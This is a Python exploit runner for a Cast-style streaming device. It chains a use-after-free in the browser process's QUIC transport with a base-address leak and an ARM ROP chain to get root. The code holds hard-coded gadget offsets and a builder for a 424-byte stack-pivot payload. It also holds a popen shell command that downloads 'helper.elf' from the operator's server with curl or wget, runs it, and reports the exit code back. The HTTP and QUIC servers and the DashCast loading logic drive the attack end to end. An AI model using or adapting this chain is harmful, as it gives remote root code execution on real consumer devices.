#!/usr/bin/env python3
"""Single-attempt L05G root exploit runner (browser-process ROP -> helper download/exec).

Third-party packages (pychromecast, aioquic) are imported LAZILY inside the functions
that use them. Offline imports of this module require only Python stdlib and sibling
modules.

Expects sys.path to contain this l05g_root_lib directory (plus third-party packages
from requirements.txt when executing live exploits).

Only existing window.__ulfList handles are used for URLLoaderFactory; never touches
Wi-Fi configuration, multizone, factory reset, port 9000, or auth tokens.
"""
import asyncio
import hashlib
import json
import os
import socket
import ssl
import struct
import threading
import time
from collections import Counter, defaultdict
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import uaf_js
import uaf_lab
import wire_idb as W
import build_leak_msg

_DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'data')

WRITE_HEX_JS = r'''
  function writeHexCM(dst, hexs) {
    for (var i = 0; i < hexs.length; i += 8) {
      var chunk = hexs.substring(i, i + 8);
      while (chunk.length < 8) chunk += '0';
      var v = parseInt(chunk, 16) >>> 0;
      var le = ((v & 0xff) << 24) | ((v & 0xff00) << 8) | ((v >>> 8) & 0xff00) | ((v >>> 24) & 0xff);
      w32((dst + (i >>> 1))>>>0, le >>> 0);
    }
  }
'''

# ROP offsets relative to browser-process cast_shell base (ebCS_B) for verified build.
TRAMP_VPTR_OFF = 0x391e3ec          # [[vptr]+0x1c] -> slot 0x391e408 holding Thumb ptr 0x201aae5
G2_THUMB_OFF = 0x294da8f            # 0x294da8e: mov sp, r4 ; pop {r4, r5, r7, pc}
G_A_THUMB_OFF = 0xa6860b            # 0xa6860a: add r0, sp, #0x90 ; pop.w {r3,r8,sb,sl,fp} ; pop {r4,r5,r6,r7,pc}
POP_R1_THUMB_OFF = 0x89a691         # 0x89a690: pop {r1, pc}
POP_R0_THUMB_OFF = 0x799115         # 0x799114: pop {r0, pc}
POPEN_THUMB_OFF = 0x16a4dbd         # 0x16a4dbc: popen PLT veneer (Thumb)
SLEEP_THUMB_OFF = 0x16b20e1         # 0x16b20e0: sleep PLT veneer (Thumb)
R_STR_OFF = 0x38cb70                # "r\0" in .rodata


def _load_vt_strict():
    raw = open(os.path.join(_DATA_DIR, 'vt_strict.bin'), 'rb').read()
    n = len(raw) // 4
    vals = struct.unpack('<%dI' % n, raw[:n * 4])
    by_low = defaultdict(list)
    for va in vals:
        by_low[va & 0xfff].append(va)
    return by_low


def _score_ebcs_base(bodies, by_low_vt):
    vc = defaultdict(Counter)
    for b in bodies:
        n = len(b) // 4
        w = struct.unpack('<%dI' % n, b[:n * 4])
        for val in w:
            if val < 0x10000000 or val > 0xf0000000:
                continue
            for va in by_low_vt.get(val & 0xfff, ()):
                eb = val - va
                if 0x10000000 <= eb <= 0xf0000000 and (eb & 0xfff) == 0:
                    vc[eb][va] += 1
    scored = []
    for eb, c in vc.items():
        sc = sum(min(cnt, 5) for cnt in c.values())
        scored.append((sc, len(c), eb))
    scored.sort(reverse=True)
    return scored[:5]


def _build_connect(url_str, fp):
    m = W.MojoMsg(0, 0, flags=0, version=0, p_size=32)
    url_struct = m.alloc(struct.pack('<II', 16, 0), 16)
    uarr = m.array_u8(url_str.encode())
    m.ptr(url_struct + 8, uarr)
    m.ptr(m.P + 8, url_struct)
    arr_off = m.alloc(struct.pack('<II', 16, 1) + b'\x00' * 8, 16)
    el_off = m.alloc(struct.pack('<II', 24, 0) + b'\x00' * 16, 24)
    s1 = m.array_u8(b'sha-256')
    m.ptr(el_off + 8, s1)
    s2 = m.array_u8(fp.encode())
    m.ptr(el_off + 16, s2)
    m.ptr(arr_off + 8, el_off)
    m.ptr(m.P + 16, arr_off)
    m.u32(m.P + 24, 0)
    m.u32(m.P + 28, 0)
    m.finalize()
    return m.msg_bytes


def _build_ul_tpl_clean(Lval, bb_size, host_ip, http_port, origin_port, N=8):
    msgs = []
    for j in range(N):
        bb = bytearray([0x11 + j] * bb_size)
        m = build_leak_msg.make_ulr_post(
            'http://%s:%d/u?j=%d&bb=%d&cb=%d' % (host_ip, http_port, j, bb_size, int(time.time() * 1000) % 1000000000 + j),
            bytes(bb), Lval, origin_host=host_ip, origin_port=origin_port)
        msgs.append(m)
    tpl = bytearray(8 + 8 * N)
    struct.pack_into('<I', tpl, 0, N)
    cur = 8 + 8 * N
    for i, m in enumerate(msgs):
        cur = (cur + 7) & ~7
        while len(tpl) < cur:
            tpl.append(0)
        struct.pack_into('<II', tpl, 8 + i * 8, cur, len(m))
        tpl.extend(m)
        cur += len(m)
    return bytes(tpl)


def _tcp_open(host, port, timeout=1.5):
    try:
        sk = socket.create_connection((host, int(port)), timeout=timeout)
        sk.close()
        return True
    except Exception:
        return False


def _port_busy_tcp(p):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(('0.0.0.0', int(p)))
        s.close()
        return False
    except OSError:
        s.close()
        return True


def _port_busy_udp(p):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.bind(('0.0.0.0', int(p)))
        s.close()
        return False
    except OSError:
        s.close()
        return True


def build_rop_payload(eb_b, cmd_shell):
    """Builds the 424-byte fake QuicTransportStream + stack-pivot ROP layout.

    Pure function (no I/O) — also exercised by offline unit tests.
    """
    assert b'\x00' not in cmd_shell and b"'" not in cmd_shell
    assert 0xa0 + len(cmd_shell) + 1 <= 424, (len(cmd_shell),)
    b = bytearray(424)
    struct.pack_into('<I', b, 0x00, (eb_b + TRAMP_VPTR_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x08, (eb_b + G2_THUMB_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x0c, (eb_b + G_A_THUMB_OFF) & 0xffffffff)
    for off in range(0x10, 0x34, 4):
        struct.pack_into('<I', b, off, 0)
    struct.pack_into('<I', b, 0x34, (eb_b + POP_R1_THUMB_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x38, (eb_b + R_STR_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x3c, (eb_b + POPEN_THUMB_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x40, (eb_b + POP_R0_THUMB_OFF) & 0xffffffff)
    struct.pack_into('<I', b, 0x44, 3600)
    struct.pack_into('<I', b, 0x48, (eb_b + SLEEP_THUMB_OFF) & 0xffffffff)
    b[0xa0:0xa0 + len(cmd_shell)] = cmd_shell
    b[0xa0 + len(cmd_shell)] = 0
    return bytes(b)


def build_render_cmd_shell(server_ip, http_port):
    """Shell command run once by popen; downloads helper over HTTP from our server."""
    cmd = (
        'cd /data/chrome/tmp; (curl -s -o .hr http://%s:%d/helper.elf || '
        'wget -q -O .hr http://%s:%d/helper.elf) && chmod 700 .hr && ./.hr; '
        'rc=$?; curl -s http://%s:%d/hr_rc?rc=$rc >/dev/null'
        % (server_ip, http_port, server_ip, http_port, server_ip, http_port)
    )
    assert len(cmd) <= 263, len(cmd)
    return cmd.encode('ascii')


def fill_payload_template(conn_hex):
    extra = open(os.path.join(_DATA_DIR, 'payload.js.tmpl')).read()
    px_hex = open(os.path.join(_DATA_DIR, 'px_code.bin'), 'rb').read().hex()
    px_offs = json.dumps(json.load(open(os.path.join(_DATA_DIR, 'px_offs.json'))))
    ul_hex = open(os.path.join(_DATA_DIR, 'ul_code.bin'), 'rb').read().hex()
    ul_offs = json.dumps(json.load(open(os.path.join(_DATA_DIR, 'ul_offs.json'))))
    for tok, val in (
        ('@CONN_HEX@', conn_hex), ('@PX_HEX@', px_hex), ('@PX_OFFS@', px_offs),
        ('@UL_HEX@', ul_hex), ('@UL_OFFS@', ul_offs),
    ):
        assert extra.count(tok) == 1, tok
        extra = extra.replace(tok, val)
    assert '@PX_' not in extra and '@UL_' not in extra and '@CONN_' not in extra
    return extra


def run_exploit_once(cfg, log=print):
    """Run one full ebCS_B-measurement + UAF ROP attempt. Always tears down local servers."""
    # Lazy third-party imports with actionable message.
    try:
        from aioquic.quic.configuration import QuicConfiguration, QuicProtocolVersion
        from aioquic.asyncio.server import serve
        from aioquic.asyncio.protocol import QuicConnectionProtocol
        import aioquic.quic.events as qev
    except ImportError as e:
        raise RuntimeError('aioquic (1.1.0) not installed; run: pip install -r requirements.txt (%s)' % e)

    target = cfg['target_ip']
    server_ip = cfg['server_ip']
    ssh_port = int(cfg.get('ssh_port', 2222))
    quic_port = int(cfg['quic_port'])
    http_port = int(cfg['http_port'])
    lab_port = int(cfg['lab_port'])
    cert_pem = cfg['cert_pem']
    key_pem = cfg['key_pem']
    helper_elf = cfg['helper_elf']
    cast_uuid = cfg.get('cast_uuid')
    root_ssh_probe = cfg.get('root_ssh_probe')
    timing = {'t_attempt_start': time.time()}

    busy = [p for p in (lab_port, http_port) if _port_busy_tcp(p)]
    if _port_busy_udp(quic_port):
        busy.append(('udp', quic_port))
    if busy:
        raise RuntimeError('Local ports busy on host (refusing to touch unknown processes): %s' % (busy,))

    by_low_vt = _load_vt_strict()
    cert_der = ssl.PEM_cert_to_DER_cert(open(cert_pem, 'r').read())
    fp_str = ':'.join('%02x' % b for b in hashlib.sha256(cert_der).digest())

    qt_state = {'protos': [], 'no_ack': False, 'dg_rx': []}

    class MyQProto(QuicConnectionProtocol):
        def quic_event_received(self, event):
            try:
                if isinstance(event, qev.DatagramFrameReceived):
                    qt_state['dg_rx'].append((time.time(), bytes(event.data)))
                    return
            except Exception:
                pass
            try:
                if isinstance(event, qev.StreamDataReceived) and event.stream_id % 4 == 2:
                    return
                super().quic_event_received(event)
            except Exception:
                pass

    _orig_cm = MyQProto.connection_made

    def _cm(self, transport):
        _orig_cm(self, transport)
        qt_state['protos'].append(self)
        try:
            q = self._quic
            _orig_ack = q._write_ack_frame

            def _ack_wrap(builder, space, now, _orig=_orig_ack):
                if qt_state.get('no_ack'):
                    space.ack_at = None
                    return
                return _orig(builder, space, now)
            q._write_ack_frame = _ack_wrap
        except Exception:
            pass
    MyQProto.connection_made = _cm

    loop = asyncio.new_event_loop()

    async def _start_quic():
        qcfg = QuicConfiguration(is_client=False, alpn_protocols=['wq-vvv-01'],
                                 supported_versions=[QuicProtocolVersion.DRAFT_29])
        qcfg.load_cert_chain(cert_pem, key_pem)
        qcfg.max_datagram_frame_size = 65536
        srv = await serve('0.0.0.0', quic_port, configuration=qcfg, create_protocol=MyQProto)
        qt_state['srv'] = srv

    def _quic_thread():
        asyncio.set_event_loop(loop)
        loop.run_until_complete(_start_quic())
        loop.run_forever()

    qth = threading.Thread(target=_quic_thread, daemon=True)
    qth.start()
    time.sleep(1.0)

    ul_bodies = []
    ul_reqs = []
    ul_lock = threading.Lock()

    class _ThreadingHTTP(ThreadingHTTPServer):
        daemon_threads = True
        allow_reuse_address = True
        request_queue_size = 128
        block_on_close = False

    class ULHandler(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_OPTIONS(self):
            body = b'ok'
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Access-Control-Allow-Methods', 'POST, GET, OPTIONS')
            self.send_header('Access-Control-Allow-Headers', '*')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Connection', 'close')
            self.end_headers()
            try:
                self.wfile.write(body)
            except Exception:
                pass

        def do_GET(self):
            ip = self.client_address[0] if self.client_address else '?'
            with ul_lock:
                ul_reqs.append((time.time(), self.path, ip, 'GET'))
            if self.path.startswith('/helper.elf'):
                body = helper_elf
                self.send_response(200)
                self.send_header('Content-Type', 'application/octet-stream')
                self.send_header('Content-Length', str(len(body)))
                self.send_header('Connection', 'close')
                self.end_headers()
                try:
                    self.wfile.write(body)
                except Exception:
                    pass
                self.close_connection = True
                return
            body = b'ok'
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Connection', 'close')
            self.end_headers()
            try:
                self.wfile.write(body)
            except Exception:
                pass
            self.close_connection = True

        def do_POST(self):
            try:
                self.connection.settimeout(15.0)
                clen = int(self.headers.get('Content-Length') or 0)
                chunks = []
                got = 0
                while got < clen:
                    b = self.rfile.read(min(65536, clen - got))
                    if not b:
                        break
                    chunks.append(b)
                    got += len(b)
                body = b''.join(chunks)
                with ul_lock:
                    ul_bodies.append((self.path, body))
            except Exception:
                body = b''
            resp = b'ok'
            try:
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.send_header('Content-Length', str(len(resp)))
                self.send_header('Connection', 'close')
                self.end_headers()
                self.wfile.write(resp)
            except Exception:
                pass
            self.close_connection = True

    ul_srv = _ThreadingHTTP(('0.0.0.0', http_port), ULHandler)
    threading.Thread(target=ul_srv.serve_forever, daemon=True).start()

    extra = fill_payload_template(_build_connect('quic-transport://%s:%d/q' % (server_ip, quic_port), fp_str).hex())
    beacon_base = 'http://%s:%d' % (server_ip, lab_port)
    js = uaf_js.build_js(WRITE_HEX_JS + extra, beacon_base_url=beacon_base).replace('__BULF_IDX__', '0')
    uaf_lab.HOST = target
    lab = uaf_lab.Lab(js, prelude_ok_timeout=20.0, lab_port=lab_port, tsrv_ports=[],
                      server_ip=server_ip, cast_uuid=cast_uuid)
    lab.tpl_store = {
        'ul_8192_20': _build_ul_tpl_clean(8192, 20, server_ip, http_port, lab_port, 8).hex(),
    }

    cc = None

    def wait_pred(pred, timeout_s):
        t0 = time.time()
        while time.time() - t0 < timeout_s:
            with lab.lock:
                reps = list(lab.reports)
            found = [r for r in reps if pred(r[0], r[1])]
            if found:
                return found
            time.sleep(0.05)
        return []

    def fresh_page(tag):
        nonlocal cc
        try:
            import pychromecast
            from pychromecast.controllers.dashcast import DashCastController
        except ImportError as e:
            raise RuntimeError('pychromecast not installed; run: pip install -r requirements.txt (%s)' % e)
        for _sub in range(4):
            lab.prelude_ok.clear()
            with lab.lock:
                lab.reports.clear()
            lab.ctrl_cmd = 'IDLE'
            try:
                if cc is not None:
                    try:
                        cc.quit_app()
                    except Exception:
                        pass
                    time.sleep(1.0)
                    try:
                        cc.disconnect()
                    except Exception:
                        pass
                    cc = None
                    time.sleep(0.6)
                for _ in range(30):
                    if _tcp_open(target, 8008) and _tcp_open(target, 8009):
                        break
                    time.sleep(0.5)
                cc = pychromecast.get_chromecast_from_host(
                    (target, 8009, cast_uuid, 'L05G', None), tries=2, timeout=6, retry_wait=1)
                cc.wait(timeout=10)
                dc = DashCastController()
                cc.register_handler(dc)
                time.sleep(0.5)
                try:
                    cc.quit_app()
                except Exception:
                    pass
                time.sleep(1.0)
                try:
                    cc.start_app('84912283')
                except Exception:
                    pass
                time.sleep(1.8)
                dc.load_url('http://%s:%d/index.html?%s&cb=%d' % (server_ip, lab_port, tag, int(time.time() * 1000)), force=True)
            except Exception as e:
                log('[runner] load exc: %s' % str(e)[:120])
                time.sleep(2.0)
                continue
            t0 = time.time()
            while time.time() - t0 < 20.0 and not lab.prelude_ok.is_set():
                time.sleep(0.1)
            if lab.prelude_ok.is_set():
                r_qt = wait_pred(lambda t, d: t == 'qt_ready' and not d.startswith('hQT=0'), 22.0)
                if r_qt:
                    return r_qt[-1][1]
        return None

    def do_on_loop(fn, timeout=4.0):
        ev = threading.Event()
        box = {'err': None, 'res': None}

        def cb():
            try:
                box['res'] = fn()
            except Exception as e:
                box['err'] = repr(e)
            finally:
                ev.set()
        loop.call_soon_threadsafe(cb)
        ok = ev.wait(timeout)
        return ok, box['res'], box['err']

    def open_v():
        proto = qt_state['protos'][-1]
        sid = proto._quic.get_next_available_stream_id(is_unidirectional=True)
        proto._quic.send_stream_data(sid, b'A' * 16, end_stream=False)
        proto.transmit()
        return sid

    def rst_v():
        proto = qt_state['protos'][-1]
        proto._quic.reset_stream(qt_state['sid'], 0)
        proto.transmit()

    def measure_ebcs_b():
        qtr = fresh_page('p0')
        log('[P1] qtr=%s tcp8008=%s' % (qtr, _tcp_open(target, 8008)))
        ulfs_len = 12
        with lab.lock:
            for t, d in lab.reports:
                if t == 'PRELUDE_OK' and d.startswith('ulfs='):
                    try:
                        ulfs_len = int(d.split('=')[1])
                    except Exception:
                        pass
        qt_state['no_ack'] = True
        lab.ctrl_cmd = 'MKP:20:mk0'
        wait_pred(lambda t, d: t == 'make_parks_done' and d.startswith('mk0 '), 8.0)
        lab.ctrl_cmd = 'WRSL:20:wr0'
        wait_pred(lambda t, d: t == 'write_slices_done' and d.startswith('wr0 '), 5.0)
        lab.ctrl_cmd = 'DRN:0:dr0'
        wait_pred(lambda t, d: t == 'drain_done' and d.startswith('dr0 '), 4.0)
        qt_state['no_ack'] = False

        base_votes = Counter()
        for cand in (5, 7, 0, 3, 2):
            if cand >= ulfs_len:
                continue
            with ul_lock:
                ul_bodies[:] = []
            tg = 'p1c%d' % cand
            lab.ctrl_cmd = 'ULN:%d:3:8192:20:%s' % (cand, tg)
            uls = wait_pred(lambda t, d, tg=tg: t == 'ul_sent' and d.startswith(tg + ' '), 5.0)
            time.sleep(1.6)
            with ul_lock:
                bnow = [b for (rq, b) in ul_bodies if 'bb=20' in rq]
            top = _score_ebcs_base(bnow, by_low_vt) if bnow else []
            log('[P1] cand=%d ul=%s nb=%d top=%s' % (
                cand, uls[-1][1] if uls else None, len(bnow),
                [(hex(x[2]), x[0], x[1]) for x in top[:3]]))
            if top and top[0][0] >= 25 and top[0][0] >= (top[1][0] * 1.15 if len(top) > 1 else 0):
                base_votes[top[0][2]] += 1
                if base_votes[top[0][2]] >= 2:
                    return top[0][2]
        if base_votes:
            return base_votes.most_common(1)[0][0]
        return 0

    res = {'ebCS_B': 0, 'b0_ok': False, 'dg': [], 'pre': None, 'helper_fetched': False, 'timing': timing}
    try:
        lab.start_servers()
        timing['lab_port_bound'] = lab.lab_port
        eb_cs_b = measure_ebcs_b()
        timing['t_ebcs_ready'] = time.time()
        res['ebCS_B'] = eb_cs_b
        log('[P1] RESULT ebCS_B=%s tcp8008=%s' % (hex(eb_cs_b) if eb_cs_b else None, _tcp_open(target, 8008)))
        qt_state['no_ack'] = False
        if not eb_cs_b or not _tcp_open(target, 8008):
            return res

        qtr3 = fresh_page('roppg')
        log('[ROP] qtr3=%s' % qtr3)
        if not qtr3:
            return res

        cmd_shell = cfg.get('custom_cmd_shell') or build_render_cmd_shell(server_ip, http_port)
        rb = build_rop_payload(eb_cs_b, cmd_shell)
        exp_b0 = (eb_cs_b + TRAMP_VPTR_OFF) & 0xffffffff
        bhex = rb.hex()

        qt_state['no_ack'] = False
        ok, sid, err = do_on_loop(open_v)
        qt_state['sid'] = sid
        time.sleep(0.4)
        lab.ctrl_cmd = 'MKP:76:mkrop'
        mp = wait_pred(lambda t, d: t == 'make_parks_done' and d.startswith('mkrop '), 6.0)
        lab.ctrl_cmd = 'DRN:0:drrop'
        dr = wait_pred(lambda t, d: t == 'drain_done' and d.startswith('drrop '), 4.0)
        do_on_loop(rst_v)
        time.sleep(0.25)
        qt_state['no_ack'] = True
        lab.ctrl_cmd = 'SBHEX:' + bhex
        bs = wait_pred(lambda t, d: t == 'bs_hex_set', 4.0)
        lab.ctrl_cmd = 'WRSL:76:wrrop'
        wr = wait_pred(lambda t, d: t == 'write_slices_done' and d.startswith('wrrop '), 5.0)
        exp_b0_hex = format(exp_b0, 'x')
        b0_wr_ok = bool(wr and ('b0=' + exp_b0_hex) in wr[-1][1])
        b0_bs_ok = bool(bs and ('b0=' + exp_b0_hex) in bs[-1][1])
        res['b0_ok'] = b0_wr_ok and b0_bs_ok
        log('[ROP] bs=%s WRSL=%s exp_b0=%#x b0_ok=%s' % (
            bs[-1][1] if bs else None, wr[-1][1] if wr else None, exp_b0, res['b0_ok']))
        time.sleep(0.25)
        if not res['b0_ok']:
            log('[ROP] ABORT before GACC: BRAW content mismatch')
            return res

        qt_state['dg_rx'] = []
        cur_rid = 9040
        lab.ctrl_cmd = 'GACC:%d:0' % cur_rid
        timing['t_gacc_sent'] = time.time()
        pu = wait_pred(lambda t, d: t == 'pre_gacc' and d.startswith('r=%d ' % cur_rid), 4.0)
        time.sleep(2.0)
        dgs = [d.decode('latin1', 'replace')[:20] for ts, d in qt_state['dg_rx']]
        res['pre'] = pu[-1][1] if pu else None
        res['dg'] = dgs
        with ul_lock:
            hreqs = [(ts, rq) for (ts, rq, ip, m) in ul_reqs if 'helper.elf' in rq]
        res['helper_fetched'] = bool(hreqs)
        if hreqs:
            timing['t_helper_http'] = hreqs[0][0]
        log('[ROP] after GACC pre=%s dg=%s tcp8008=%s tcp8009=%s helper_reqs=%s' % (
            res['pre'], dgs, _tcp_open(target, 8008), _tcp_open(target, 8009), [rq for _, rq in hreqs]))

        deadline = time.time() + 65.0
        while time.time() < deadline:
            if root_ssh_probe and root_ssh_probe():
                res['root_seen_in_runner'] = True
                break
            with ul_lock:
                hf = [ts for (ts, rq, ip, m) in ul_reqs if 'helper.elf' in rq]
                rc_hits = [(ts, rq) for (ts, rq, ip, m) in ul_reqs if rq.startswith('/hr_rc?rc=')]
            if hf:
                res['helper_fetched'] = True
                timing.setdefault('t_helper_http', hf[0])
            if rc_hits:
                timing.setdefault('t_helper_exit', rc_hits[-1][0])
                try:
                    res['helper_rc'] = int(rc_hits[-1][1].split('rc=')[1].split('&')[0])
                except Exception:
                    res['helper_rc'] = None
                log('[helper] reported exit rc=%s at t=+%.2fs after GACC' % (
                    res['helper_rc'], timing.get('t_helper_exit', time.time()) - timing['t_gacc_sent']))
                break
            time.sleep(1.0)
        with ul_lock:
            rc_hits = [(ts, rq) for (ts, rq, ip, m) in ul_reqs if rq.startswith('/hr_rc?rc=')]
        if rc_hits and res.get('helper_rc') is None:
            try:
                res['helper_rc'] = int(rc_hits[-1][1].split('rc=')[1].split('&')[0])
            except Exception:
                res['helper_rc'] = None
        return res
    finally:
        timing['t_attempt_end'] = time.time()
        qt_state['no_ack'] = False
        try:
            if cc is not None:
                cc.disconnect()
        except Exception:
            pass
        try:
            lab.stop_servers()
        except Exception:
            pass
        try:
            ul_srv.shutdown()
            ul_srv.server_close()
        except Exception:
            pass
        def _stop_loop():
            try:
                if qt_state.get('srv'):
                    qt_state['srv'].close()
            except Exception:
                pass
            loop.stop()
        try:
            loop.call_soon_threadsafe(_stop_loop)
            qth.join(timeout=3.0)
            if not loop.is_closed():
                loop.close()
        except Exception:
            pass
